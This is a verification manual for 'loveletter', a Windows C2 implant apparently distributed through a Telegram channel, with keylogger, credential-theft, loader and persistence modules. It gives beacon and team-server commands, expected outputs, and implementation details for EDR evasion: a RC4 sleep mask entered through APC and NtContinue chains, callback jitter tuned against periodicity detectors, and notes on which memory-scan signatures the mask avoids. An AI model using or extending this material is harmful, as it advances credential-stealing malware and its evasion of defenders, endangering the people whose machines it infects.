# loveletter — VM verification manual

> **RIPwned - https://t.me/ripwned**
> **@imwfso**

> **Payload modules:** `Keylogger`, `Creds`, `Grabber`, `Loader`, `Persistence` and `Screencap` are not in this tree. The subscriber edition carries them as reference editions (the mechanism in textbook form, reduced on purpose); the full implementations are RIPwned bench-internal. Steps below that exercise them refer to the bench builds.

**Features under test:** percent jitter (server-tunable callback band) and the
Sprinter-style sleep mask driven by the cadence draw.
**Build tag:** `loveletter-v0.6.1-v3chan` (source tree at the commit that ships
`src/Cadence.h` and `src/Sprinter.h/.cpp`).
**Case ID:** LAB-LOVELETTER-C2
**Status of the reference numbers in this manual:** `unverified` — one host run
per configuration (Win10 19045, MSVC x64, loopback only). No VM pcap, no Zeek or
Suricata pass, no second engineer. Treat every "expected" line as a target to
compare against, not as proof.

---

## 0. Rules for this manual

1. Everything in sections 4–11 runs **inside a VM snapshot**. Nothing here runs
   on the bench host; the host-side harnesses were already executed once to
   produce the reference numbers.
2. Never install persistence in the VM. Every beacon command below carries
   `--skip=persist,keylog,creds,grab,loader`; if you remove that flag you own
   the cleanup in section 11.
3. The image mask (`--sleep-mask=image`) is **not** part of this procedure. See
   section 9 for why.
4. Record evidence as you go: command, output, and the pass/fail line. Section
   12 has the table.

---

## 1. What changed

| Area | Before | After |
|---|---|---|
| Cadence | `old` / `sym` / `exp`, fixed at start | plus `pct`: uniform `base*(1±N/100)` |
| Tuning | restart or rebuild | `jitter <0-100>`, `jitter <old\|sym\|exp\|pct>`, `jitter status` arrive as tasks on the next poll |
| Wait | one plain `WaitForSingleObjectEx` on the stop event | optionally masked: RC4 encrypt → wait → decrypt, all on fake stacks, entered by a special APC |
| Interval source | inside `C2.cpp` | `src/Cadence.h`, shared by the implant and the harness |

New flags: `--c2-jitter=pct`, `--c2-jitter-pct=N`, `--sleep-mask=off|arena|image`.

New files: `src/Cadence.h`, `src/Sprinter.h`, `src/Sprinter.cpp`,
`tools/jitter_test.cpp`, `tools/sprinter_test.cpp`, `tools/apc_probe.cpp`,
`tools/chain_probe.cpp`, `tools/rc4_probe.cpp`, four `build_*_test/probe.bat`
files, and this manual.

---

## 2. Artifacts to copy to the VM

Copy the built binaries and the server side; the VM does not need MSVC.

```
build\LoveLetter.exe          the beacon (payload modules linked, skipped at run)
build\upload_test.exe         host-safe v3 beacon + upload harness (no payload invoked)
build\jitter_test.exe         cadence draw harness (pure math)
build\sprinter_test.exe       sleep-mask harness (canary arena + watcher thread)
build\apc_probe.exe           APC argument-order probe
build\chain_probe.exe         context-chain plumbing probe
build\rc4_probe.exe           SystemFunction032 block-shape probe
tools\c2_server.py            team server
tools\c2_measure.py           wire profiler (intervals, sizes, entropy, verdicts)
tools\luv_crypto.py           v2 AEAD (server side)
tools\v3_crypto.py            v3 handshake crypto (server side)
tools\make_lab_cert.py        lab TLS cert for the v3 HTTPS leg
```

The server needs Python 3.11+; the v3 HTTPS leg additionally needs the
`cryptography` package for the lab certificate. The v1/v2 TCP leg needs neither.

---

## 3. Prerequisites

- [ ] VM snapshot taken; snapshot name recorded.
- [ ] Files from section 2 copied to the VM, e.g. `C:\lab\`.
- [ ] Free ports: TCP `4444` (v1/v2) and `8443` (v3 HTTPS).
- [ ] `python -c "import cryptography"` succeeds on the VM (v3 only).
- [ ] `%LOCALAPPDATA%\LoveLetter` does not exist on the VM (the beacon creates it).

---

## 4. Procedure A — harnesses on the VM

These need no server and no payload. Run them first; they fail fast if the
target OS disagrees with the build.

### A1 — cadence draws

```
build\jitter_test.exe
```

Expected (reference run, host):

```
[PASS] floor draw == base + word % (base/3 + 1)
[PASS] symmetric draw == base/2 + word % base
[PASS] exponential draw == capped inverse-CDF expression
[PASS] 60 s @ 20% band is 48000..72000 ms
[PASS] 200000 draws at 60 s / 20% all land inside 48 s .. 72 s
[PASS] percent draw never returns 0 ms
[PASS] draws reach both band edges (48000 and 72000 ms)
[PASS] percent 0 returns the base interval unchanged
[PASS] percent above 100 clamps to 100
[PASS] base 0 returns 0 on every shape (beacon reads it as no wait)
[PASS] base UINT32_MAX at 100% never wraps to 0
[PASS] percentBand clamps to the uint32 range

monte carlo: 200000 draws per row, base 60000 ms (60 s)
  old (floor)  min 60000  max 80000   mean 69994  cv 0.082  regularity 0.918
  sym          min 30000  max 89999   mean 60018  cv 0.288  regularity 0.712
  exp          min     0  max 480000  mean 60090  cv 0.998  regularity 0.002
  pct 10       min 54000  max 66000   mean 60014  cv 0.058  regularity 0.942
  pct 20       min 48000  max 72000   mean 59972  cv 0.116  regularity 0.884
  pct 50       min 30000  max 90000   mean 60048  cv 0.288  regularity 0.712

ALL CHECKS PASSED (0 failures)
```

**Pass:** exit code 0 and every `[PASS]`. The `pct 20` row is the feature; the
`exp` row is the control that proves the rig measures something real.

### A2 — sleep mask

```
build\sprinter_test.exe
```

Expected (reference run, host):

```
arena 000001B4A1460000  61440 bytes  entry=special-apc  status=ok
[PASS] canary written before the masked sleep
drawn 1511 ms (band 1200..1800)  elapsed 1516 ms  reported 1511 ms  status=ok
[PASS] maskSleep returned through the chain
[PASS] watcher saw ciphertext inside the masked window
[PASS] canary intact after the mask
[PASS] module waited the drawn interval
[PASS] elapsed wall time matches the drawn interval
[PASS] drawn interval sits inside the percent band
[PASS] second masked sleep re-entered the chain
[PASS] second sleep waited its own draw
[PASS] canary intact after the second mask

ALL CHECKS PASSED (0 failures)
```

**Pass:** exit code 0. `watcher saw ciphertext` is the mask working;
`canary intact after the mask` is the decrypt step; `elapsed` within ~600 ms of
`drawn` is the jitter surviving the mask.

If A2 fails, run the two probes before touching anything else:

```
build\chain_probe.exe     -> "resumed after the chain; step hits=2"
build\rc4_probe.exe       -> "encrypt status=0x00000000", "round trip restored plaintext"
```

### A3 — the two host facts (optional, only if A2 misbehaves)

```
build\apc_probe.exe
```

Reference output on Win10 19045:

```
Ex2 (h, r, a1, a2, a3, flags=1)   status=0xC0000008
Ex2 (flags=1, h, r, a1, a2, a3)   status=0xC000000D
plain (h, r, a1, a2, a3)          status=0x00000000
```

That is why the module enters through `QueueUserAPC2` and not through the raw
`NtQueueApcThreadEx2` export.

---

## 5. Procedure B — percent jitter on the wire

### B1 — start the server

```
python tools\c2_server.py --host 127.0.0.1 --tcp-host 127.0.0.1 --port 4444 ^
    --https-port 8443 --outbox C:\lab\outbox --events C:\lab\events_pct20.jsonl
```

Expected banner:

```
[*] loveletter C2 server (cleartext LUV1/LUV2) on 127.0.0.1:4444
[*] v3 HTTPS listener on https://127.0.0.1:8443
```

### B2 — start the beacon

```
build\LoveLetter.exe --no --bypass=none --skip=persist,keylog,creds,grab,loader ^
    --c2=127.0.0.1:8443 --c2-proto=v3 --c2-jitter=pct --c2-jitter-pct=20 ^
    --c2-interval=2 --sleep-mask=off --duration=120
```

Expected in the beacon log:

```
[c2] beacon thread started -> 127.0.0.1:8443 (2s interval, proto=v3-https, jitter=pct)
[c2] jitter mode=pct pct=20 base=2000ms band=1600..2400ms
```

### B3 — measure

```
python tools\c2_measure.py C:\lab\events_pct20.jsonl
```

**Pass if all hold:**

- `period min >= 1.6s` and `period max <= 2.4s` (the 2000 ms ± 20 % band)
- `cv` between 0.09 and 0.13
- `regularity` between 0.87 and 0.91
- detector line reads `periodicity (regularity > 0.35): regular`

The verdict **should** say `regular`. Percent jitter is an operator-control
feature, not a periodicity fix — see section 13.

---

## 6. Procedure C — contrast: the long tail

Same server, new events file, exponential draw:

```
build\LoveLetter.exe --no --bypass=none --skip=persist,keylog,creds,grab,loader ^
    --c2=127.0.0.1:8443 --c2-proto=v3 --c2-jitter=exp ^
    --c2-interval=2 --sleep-mask=off --duration=120

python tools\c2_measure.py C:\lab\events_exp.jsonl
```

**Pass if** `regularity < 0.35` (harness reference: 0.002) and the detector line
no longer says `regular`. This is the control run: if B3 says "regular" and C
also says "regular", the profiler is not measuring cadence and both results are
void.

---

## 7. Procedure D — runtime tuning

With a live session, from the **server console**:

```
sessions
task <sid> jitter 50
result <sid>
```

**Pass if** the result body is exactly:

```
jitter mode=pct pct=50 base=2000ms band=1000..3000ms
```

Then:

```
task <sid> jitter status     -> mode/percent/base/band of the live beacon
task <sid> jitter exp        -> mode switches; the next measure shows the long tail
task <sid> jitter 250        -> "jitter percent must be 0..100"
task <sid> jitter banana     -> usage string, state unchanged
```

**Pass if** every reply arrives on the next poll, with no restart and no rebuild,
and the invalid inputs leave the cadence untouched.

---

## 8. Procedure E — sleep mask, arena

### E1 — harness

`build\sprinter_test.exe` (Procedure A2) is the primary evidence for the mask.

### E2 — beacon with the mask on

```
build\LoveLetter.exe --no --bypass=none --skip=persist,keylog,creds,grab,loader ^
    --c2=127.0.0.1:8443 --c2-proto=v3 --c2-jitter=pct --c2-jitter-pct=20 ^
    --c2-interval=2 --sleep-mask=arena --duration=120
```

Expected in the beacon log:

```
[c2] sleep mask on: arena target, 61440 bytes (ok)
```

**Pass if** the beacon keeps polling for the whole duration, exits cleanly, and
`c2_measure.py` on the new events file reports a regularity within ~0.02 of the
unmasked run from section 5 (reference: 0.878 masked against 0.891 unmasked).
The mask must not change the cadence.

### E3 — differential memory read (optional, scaffolding)

The sensor that would actually catch this mask is specified in
`wiki/techniques/loveletter-antidetection-architecture.md` §3.3: two reads N
seconds apart over the process's `MEM_PRIVATE` RW regions, flagging a region
that flips readable → high-entropy. EdrSim v5 does not exist yet, so this step
is a hand-rolled check:

- enumerate the beacon's private RW regions (`VirtualQueryEx` from a helper
  process, or a debugger memory window);
- read each region twice, ~1 s apart, inside the sleep window;
- compute Shannon entropy per read;
- **Pass if** the arena region flips from structured to high-entropy between the
  two reads and back afterwards.

This step is scaffolding: it has not been run by the author of this manual.
Treat a negative result as "not measured", not as "mask not working".

---

## 9. Procedure F — image mask: do not run

`--sleep-mask=image` encrypts the process image across the wait. It is compiled
and linked, never executed, and it must not be used on the lab EXE:

- the main loop and the keylogger thread execute image code and will fault
  inside the encrypted window;
- for an image-backed EXE the mask is a net loss anyway — `NtProtectVirtualMemory`
  on the process's own image plus an RW→RX transition per sleep is the
  signature that "sleep mask in use" detections key on (architecture §3.4).

If you want to exercise it, use a single-threaded host process of your own, not
this beacon.

---

## 10. Optional — sensor contrast

With `build\EdrSim.dll` present:

```
build\LoveLetter.exe --no --bypass=none --skip=persist,keylog,creds,grab,loader ^
    --edr --c2=127.0.0.1:8443 --c2-proto=v3 --c2-jitter=pct --c2-jitter-pct=20 ^
    --c2-interval=2 --sleep-mask=arena --duration=120
```

Record whether the EdrSim counters change between `--sleep-mask=off` and
`--sleep-mask=arena`. EdrSim v4 has no sleep-time memory scan, so a null
difference is expected and is **not** evidence of evasion — the sensor that
would see the mask is v5 and is not built.

---

## 11. Cleanup and handback

- [ ] Beacon exits on `--duration`; stop the server with `quit`.
- [ ] Verify no persistence:
      `reg query HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v LoveLetter`
      → expected: value not found. If a run installed it, delete it and re-verify.
- [ ] Delete `C:\lab\outbox` and any `%LOCALAPPDATA%\LoveLetter` staging.
- [ ] Confirm no `LoveLetter.exe` process remains (`tasklist | findstr LoveLetter`).
- [ ] Restore the snapshot.

---

## 12. Evidence to record

| Step | What to record | Pass criterion |
|---|---|---|
| A1 | full harness output | exit 0, all `[PASS]` |
| A2 | full harness output | exit 0, `watcher saw ciphertext`, canary intact |
| B3 | `c2_measure.py` output | band respected, regularity 0.87–0.91, verdict `regular` |
| C | `c2_measure.py` output | regularity < 0.35 |
| D | server console lines | exact `jitter mode=pct pct=50 base=2000ms band=1000..3000ms` |
| E2 | beacon log + measure | `sleep mask on`, cadence within ~0.02 of B3 |
| E3 | entropy of two reads | arena flips to high-entropy in the window |
| 11 | cleanup checklist | no Run value, no process, staging deleted |

---

## 13. What this manual does not prove

- **Percent jitter does not beat a periodicity detector.** At 20 % the cadence
  scores ~0.88 against the rig's 0.35 threshold; `pct 50` reproduces `sym`
  exactly. Only the exponential draw drops below the threshold. Percent jitter
  buys a symmetric band with no floor at `base` and runtime operator control.
- **The mask does not change the traffic shape** — only what a memory reader
  sees during the wait.
- **The RC4 key sits in the module's private scratch page for the whole masked
  window.** A reader inside that window sees it.
- **One host run per configuration.** No VM pcap, no Zeek/Suricata pass, no
  second reproduction, no sensor console. Every number here is `unverified`
  until the VM run in this manual is repeated.

---

## 14. Why the code looks the way it does

Two host facts cost a full debug loop and are reproduced by the probes in
`tools/`:

1. `SystemFunction032` takes **CRYPT_BUFFER**-shaped blocks — `DWORD Length`,
   `DWORD MaximumLength`, `PVOID Buffer`, two arguments (data, key). The
   `UNICODE_STRING` variant (`USHORT` lengths) faults on the first call.
   Probe: `tools/rc4_probe.cpp`.
2. The raw `NtQueueApcThreadEx2` export rejects every argument order this host
   accepts (`0xC0000008` with a handle in position 1, `0xC000000D` with a flag
   value there); `NtQueueApcThreadEx` behaves the same, plain
   `NtQueueApcThread` succeeds. The chain therefore enters through the
   documented `QueueUserAPC2`. Probe: `tools/apc_probe.cpp`.

And one structural note: a `CONTEXT` handed to `NtContinue` must carry valid
segment registers — a zeroed `CONTEXT` (`Cs`/`Ss` = 0) is rejected, so every
step context is seeded from `RtlCaptureContext` and only `Rip`, `Rsp`, `Rcx`,
`Rdx`, `R8`, `R9` are overridden. Probe: `tools/chain_probe.cpp`.
